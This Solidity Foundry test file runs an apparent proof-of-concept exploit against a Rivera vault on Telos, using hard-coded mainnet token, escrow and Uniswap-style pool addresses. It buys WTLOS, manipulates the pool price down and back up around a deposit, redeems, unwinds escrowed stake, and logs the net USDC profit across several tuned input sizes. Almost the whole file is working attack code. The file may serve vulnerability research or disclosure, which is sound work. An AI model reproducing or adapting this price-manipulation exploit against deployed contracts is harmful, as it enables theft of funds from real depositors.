// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;
import "forge-std/Test.sol";
import "./RiveraSpot.t.sol";
interface IUniPool2 { function swap(address,bool,int256,uint160,bytes calldata) external returns (int256,int256); function token0() external view returns(address); function token1() external view returns(address); }
contract FullEconTest is Test {
    IERC20X constant WTLOS = IERC20X(0xD102cE6A4dB07D247fcc28F366A623Df0938CA9E);
    IERC20X constant STLOS = IERC20X(0xB4B01216a5Bc8F1C8A33CD990A1239030E60C905);
    IERC20X constant USDCe = IERC20X(0xF1815bd50389c46847f0Bda824eC8da914045D14);
    ITelosEscrowX constant ESCROW = ITelosEscrowX(0x95F5713A1422Aa3FBD3DCB8D553945C128ee3855);
    IUniPool2 constant OKU = IUniPool2(0xA89C1C7d0975f1A98442E96e18a292982B12b3CD);
    uint160 constant MAXLIM = 1461446703485210103287273052203988822378723970341;
    uint160 constant MINLIM = 4295128740;
    uint160 constant RESTORE_2225 = uint160(88550787793668023840983285416);
    uint160 constant PUSH_60K = uint160(3945129629379410362911094631);
    function uniswapV3SwapCallback(int256 a0,int256 a1,bytes calldata) external {
        require(msg.sender==address(OKU),"not oku");
        if(a0>0) WTLOS.transfer(msg.sender,uint256(a0));
        if(a1>0) USDCe.transfer(msg.sender,uint256(a1));
    }
    function run(uint256 usdcIn,uint160 pushLim) internal {
        uint256 snap=vm.snapshotState();
        deal(address(USDCe),address(this),usdcIn);
        USDCe.approve(address(OKU),type(uint256).max);
        WTLOS.approve(address(OKU),type(uint256).max);
        uint256 u0=USDCe.balanceOf(address(this));
        OKU.swap(address(this),false,int256(usdcIn),MAXLIM,"");
        uint256 wGot=WTLOS.balanceOf(address(this));
        RiveraAttack atk = new RiveraAttack();
        WTLOS.transfer(address(atk),wGot);
        atk.mintStlos(45000e18);
        atk.pushDown(pushLim);
        atk.deposit(10000e18);
        atk.restoreUp(RESTORE_2225);
        atk.redeemAll();
        uint256 liq=WTLOS.balanceOf(address(atk));
        atk.redeemStlos();
        uint256 esc=ESCROW.balanceOf(address(atk));
        vm.warp(block.timestamp + ESCROW.lockDuration() + 1);
        atk.withdrawEscrow();
        atk.wrapAllNative();
        uint256 wFinal=WTLOS.balanceOf(address(atk));
        atk.sweep(address(WTLOS));
        uint256 wAll=WTLOS.balanceOf(address(this));
        OKU.swap(address(this),true,int256(wAll),MINLIM,"");
        uint256 uOut=USDCe.balanceOf(address(this));
        console2.log("usdcIn",usdcIn);
        console2.log(" wtlosBought",wGot);
        console2.log(" liqWtlos",liq);
        console2.log(" escrowTlos",esc);
        console2.log(" wtlosFinalBeforeSell",wFinal);
        console2.log(" usdcOut",uOut);
        console2.log(" netUsdc",uOut-u0);
        console2.log(" grossExploitWtlos",wFinal-wGot);
        vm.revertToState(snap);
    }
    function test_run() public {
        run(430000000,PUSH_60K);
        run(425000000,PUSH_60K);
        run(440000000,PUSH_60K);
        run(430000000,uint160(6504256538020985011912221506));
    }
}
